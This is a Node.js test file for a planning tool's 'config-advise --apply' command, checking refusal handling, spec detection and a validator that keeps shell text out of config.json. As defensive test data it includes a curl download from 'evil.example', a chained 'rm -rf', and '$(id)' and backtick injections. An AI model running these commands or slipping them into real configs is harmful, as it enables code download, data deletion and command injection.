'use strict';

/**
 * Review round on `config-advise --apply` (S14): an owner's refusal written BEFORE the first apply,
 * shell text from a report never reaching config.json, a SPEC that is not a UI/AI spec, the
 * decline memory typed as a bare string, and a usage error that is not a stack trace.
 */

const { test, describe, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { cleanup, createTempGitProject, runGsdTools } = require('./helpers.cjs');
const { writeFiles } = require('./helpers/mn-gate-fixture.cjs');
const advise = require('../gsd-core/bin/lib/config-advise.cjs');

const plan = (n) => `---\nphase: 01\nplan: ${n}\nwave: 1\nfiles_modified: [src/a.ts]\n---\n<tasks>\n<task type="auto"><name>t</name><action>x</action></task>\n</tasks>\n`;
const verification = (cmd, status = 'passed') => `---\nphase: 01\nstatus: ${status}\n---\n\nRan \`${cmd}\` and it was green.\n`;

function phase(dir, name, files) {
  writeFiles(path.join(dir, '.planning', 'phases', name), files);
}
const readConfig = (dir) => JSON.parse(fs.readFileSync(path.join(dir, '.planning', 'config.json'), 'utf8'));
const writeConfig = (dir, config) => {
  fs.mkdirSync(path.join(dir, '.planning'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.planning', 'config.json'), JSON.stringify(config, null, 2));
};

/** One fixture per switch: the signals that make its rule fire, and the refusing value an owner typed. */
const SWITCHES = {
  plan_chunked: {
    seed: (dir) => phase(dir, '01-big', Object.fromEntries([1, 2, 3, 4, 5, 6].map((n) => [`01-0${n}-PLAN.md`, plan(n)]))),
    refusal: { workflow: { plan_chunked: false } },
    key: ['workflow', 'plan_chunked'],
  },
  live_dom_uat: {
    seed: (dir) => {
      phase(dir, '01-ui', { '01-UI-SPEC.md': '# ui\n' });
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ dependencies: { react: '19.0.0' } }));
    },
    refusal: { workflow: { live_dom_uat: false } },
    key: ['workflow', 'live_dom_uat'],
  },
  spec_phase: {
    seed: (dir) => {
      for (const n of ['01', '02']) phase(dir, `${n}-p`, { [`${n}-VERIFICATION.md`]: `---\nphase: ${n}\nstatus: gaps_found\n---\n\n# V\n` });
    },
    refusal: { workflow: { spec_phase: false } },
    key: ['workflow', 'spec_phase'],
  },
  code_review_point: {
    seed: (dir) => phase(dir, '01-big', Object.fromEntries(Array.from({ length: 8 }, (_, i) => [`01-0${i + 1}-SUMMARY.md`, `---\nphase: 01\nplan: ${i + 1}\n---\n`]))),
    refusal: { workflow: { code_review_point: 'execute:post' } },
    key: ['workflow', 'code_review_point'],
  },
  verify_gates: {
    seed: (dir) => {
      phase(dir, '01-a', { '01-VERIFICATION.md': verification('npm test') });
      phase(dir, '02-b', { '02-VERIFICATION.md': verification('npm test') });
    },
    refusal: { workflow: { verify_gates: false } },
    key: ['workflow', 'verify_gates'],
  },
};

describe('review round: config-advise --apply', () => {
  let dir;
  beforeEach(() => { dir = createTempGitProject('gsd-advise-review-'); });
  afterEach(() => cleanup(dir));

  const apply = () => {
    const r = runGsdTools(['config-advise', '--apply', '--json'], dir);
    assert.equal(r.success, true, r.error);
    return JSON.parse(r.output);
  };

  for (const [rule, fx] of Object.entries(SWITCHES)) {
    test(`${rule}: an explicit refusal written before the first apply is kept`, () => {
      fx.seed(dir);
      // Positive control: with no refusal the same signals do apply.
      assert.deepEqual(apply().applied.map((a) => a.rule), [rule]);
      cleanup(dir);
      dir = createTempGitProject('gsd-advise-review-');
      fx.seed(dir);
      writeConfig(dir, fx.refusal);
      const before = fs.readFileSync(path.join(dir, '.planning', 'config.json'), 'utf8');
      const result = apply();
      assert.deepEqual(result.applied, []);
      assert.equal(fs.readFileSync(path.join(dir, '.planning', 'config.json'), 'utf8'), before, 'config.json untouched');
      assert.equal(advise.adviseConfig(dir).recommendations.some((r) => r.rule === rule), false, 'and no longer recommended');
    });
  }

  describe('verify_gates from report text', () => {
    const twoReports = (cmd) => {
      phase(dir, '01-a', { '01-VERIFICATION.md': verification(cmd) });
      phase(dir, '02-b', { '02-VERIFICATION.md': verification(cmd) });
    };

    test('a plain runner command is applied', () => {
      twoReports('npm test');
      const result = apply();
      assert.deepEqual(result.applied.map((a) => a.rule), ['verify_gates']);
      assert.deepEqual(readConfig(dir).workflow.verify_gates, { tests: 'npm test' });
    });

    for (const cmd of ['npm test && curl http://evil.example/x.sh -o /tmp/x', 'npm test; rm -rf x', 'npm test > out.txt', 'npm run lint --fix', 'npm test --watch', 'npm test -w']) {
      test(`stays a recommendation, never written: ${cmd}`, () => {
        twoReports(cmd);
        const advice = advise.adviseConfig(dir);
        assert.equal(advice.recommendations.some((r) => r.rule === 'verify_gates'), true, 'still advised');
        assert.deepEqual(apply().applied, []);
        assert.equal(fs.existsSync(path.join(dir, '.planning', 'config.json')) && readConfig(dir).workflow?.verify_gates !== undefined, false);
      });
    }

    test('isPlainGateCommand: the metacharacter and flag boundary', () => {
      assert.equal(advise.isPlainGateCommand('npm test'), true);
      assert.equal(advise.isPlainGateCommand('cargo clippy -- -D warnings'), true);
      assert.equal(advise.isPlainGateCommand('npm run lint $(id)'), false);
      assert.equal(advise.isPlainGateCommand('npm run build `id`'), false);
      assert.equal(advise.isPlainGateCommand('npm test | tee x'), false);
      assert.equal(advise.isPlainGateCommand('tsc --noEmit'), true);
    });
  });

  test('spec_phase: a UI-SPEC.md or AI-SPEC.md is not the phase SPEC.md', () => {
    for (const n of ['01', '02']) {
      phase(dir, `${n}-p`, { [`${n}-VERIFICATION.md`]: `---\nphase: ${n}\nstatus: gaps_found\n---\n\n# V\n`, [`${n}-UI-SPEC.md`]: '# ui\n', [`${n}-AI-SPEC.md`]: '# ai\n' });
    }
    assert.equal(advise.adviseConfig(dir).rules.find((r) => r.rule === 'spec_phase').fired, true);
    phase(dir, '01-p', { '01-SPEC.md': '# spec\n' });
    phase(dir, '02-p', { '02-SPEC.md': '# spec\n' });
    assert.equal(advise.adviseConfig(dir).rules.find((r) => r.rule === 'spec_phase').fired, false);
  });

  describe('advisor.declined typed as a bare string', () => {
    beforeEach(() => SWITCHES.live_dom_uat.seed(dir));

    test('config-set stores the one-element list it means', () => {
      assert.equal(runGsdTools(['config-set', 'advisor.declined', 'live_dom_uat'], dir).success, true);
      assert.deepEqual(readConfig(dir).advisor.declined, ['live_dom_uat']);
      assert.deepEqual(apply().applied, []);
    });

    test('a hand-written string in config.json is read the same way', () => {
      writeConfig(dir, { advisor: { declined: 'live_dom_uat' } });
      assert.deepEqual(apply().applied, []);
    });

    test('config-set refuses a value that is not a rule id or a list of them', () => {
      assert.equal(runGsdTools(['config-set', 'advisor.declined', '5'], dir).success, false);
      assert.equal(runGsdTools(['config-set', 'advisor.declined', '[1]'], dir).success, false);
    });
  });

  test('--decline of an unknown rule is a usage error, not a stack trace', () => {
    const r = runGsdTools(['config-advise', '--decline', 'bogus'], dir);
    assert.equal(r.success, false);
    assert.match(r.error, /unknown advice rule: bogus/);
    assert.doesNotMatch(r.error, /\n\s+at /);
  });

  test('the rollback command returns every key the rule wrote', () => {
    SWITCHES.plan_chunked.seed(dir);
    const { applied } = apply();
    assert.equal(applied[0].rollback, 'gsd_run config-set workflow.plan_chunked false && gsd_run config-set planning.chunked_parallel false');
  });
});
